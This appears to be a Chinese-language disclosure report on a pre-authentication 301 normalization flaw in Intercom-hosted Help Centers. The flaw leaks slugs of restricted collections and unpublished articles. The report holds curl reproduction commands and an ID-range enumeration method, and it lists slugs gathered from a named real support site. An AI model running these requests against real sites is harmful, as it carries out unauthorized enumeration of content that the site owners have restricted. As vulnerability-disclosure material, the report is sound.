# Intercom Help Center 受限集合/未发布文章 slug 未授权泄露（%20 / 任意前缀触发鉴权前 301 规范化）

## 原理
Intercom 托管的 Help Center 对受限（audience-gated）集合返回 401，对未发布文章返回 404。
但服务端在鉴权/存在性校验**之前**先做 URL 规范化：给数字 ID 追加空格编码（%20），
或走任意路径前缀（/x/collections/{id}、/api/v1/collections/{id}），都会触发 301 规范化重定向，
Location 直接拼出真实 slug —— 相当于用 301 做了一次「存在性 + 名称」oracle，绕过 401/404。

## 前置条件
- 目标是 Intercom 托管 Help Center，路由形如 https://<HOST>/en/collections/{id}、/en/articles/{id}
- 无需任何账号/认证，公网直接访问（零 Cookie/Token）

## 复现步骤（curl，URL 必须加单引号防止 shell 吃掉 %20）
1) 基线：受限集合在正规地址被 401 拦
   curl -s -o /dev/null -w '%{http_code}\n' 'https://<HOST>/en/collections/12940735'
   → 401（旁证：GET /en/collections/12940735.json → 401 {"error":"unauthorized"}）
2) 追加 %20 触发鉴权前 301，泄露受限集合 slug
   curl -s -i 'https://<HOST>/en/collections/12940735%20' | grep -i '^location'
   → location: https://<HOST>/en/collections/12940735-promotions
3) 基线：未发布文章在正规数字 ID 接口不可见
   curl -s 'https://<HOST>/en/articles/11421517.json'
   → 404 {"error":"not_found"}（21 字节）
4) 同一手法泄露未发布文章 slug
   curl -s -i 'https://<HOST>/en/articles/11421517%20' | grep -i '^location'
   → location: https://<HOST>/en/articles/11421517-sign-up-troubleshooting-tips
5) 限界确认：slug 拿到但正文仍拿不到
   curl -s -o /dev/null -w '%{http_code}\n' 'https://<HOST>/en/articles/11421517-sign-up-troubleshooting-tips'
   → 404（正文不可得）

## 变体（任一命中即可）
- /en/collections/{id}%20 、 /en/articles/{id}%20 （空格编码）
- /x/collections/{id} 、 /api/v1/collections/{id} （任意路径前缀，服务端规范化回正规前缀）

## 批量枚举
- 集合：对 /en/collections/{id}%20 遍历相邻数字 ID。
- 文章：用 /en/articles/{id}%20 遍历数字区间。实测 11421500–11421620 共拿到 78 个文章 slug，
  其中 61 个正文/JSON 仍 404（= 未发布/受限文章）。

## 实测记录（2026-11-05，support.peakplay.com）
- 受限集合 slug 6 个：12940732-coin-bundles、12940733-free-play、12940735-promotions、
  12940736-responsible-gaming、12940737-vip-support、12940741-social-media-promotions-terms-and-conditions
- 文章 slug 共 78 个，含 61 个未发布（如 how-to-reset-your-peakplay-password、
  receipts-for-coin-bundle-purchases、completing-irs-1099-tax-forms）

## 判据
正规地址 401/404，同 ID 加 %20 后返回 301 且 Location 形如「{id}-<slug>」即成立。

## 失败时的常见原因
- %20 变体不返回 301 → 厂商已修复，或该 Help Center 没有受限集合/未发布文章（无可泄信息）
- URL 没加引号，%20 被 shell 展开吃掉 → 全部用单引号包 URL
- 收到的是跳登录页的 302/301 → 看清 Location 是否为「{id}-slug」形态，别把登录跳转当命中
- 期望正文升级 → 不行：受限文章正文仍 401/404，本手法只泄 slug/标题，属信息泄露级

## 影响与边界
- 信息泄露级（low）：未授权者可枚举全部受限集合与未发布文章的存在性、slug 与标题，
  可据此绘制内容运营蓝图（促销/合规/内部流程类标题直接可见）。
- 受限文章正文未取得（仍 401/404），不构成内容泄露。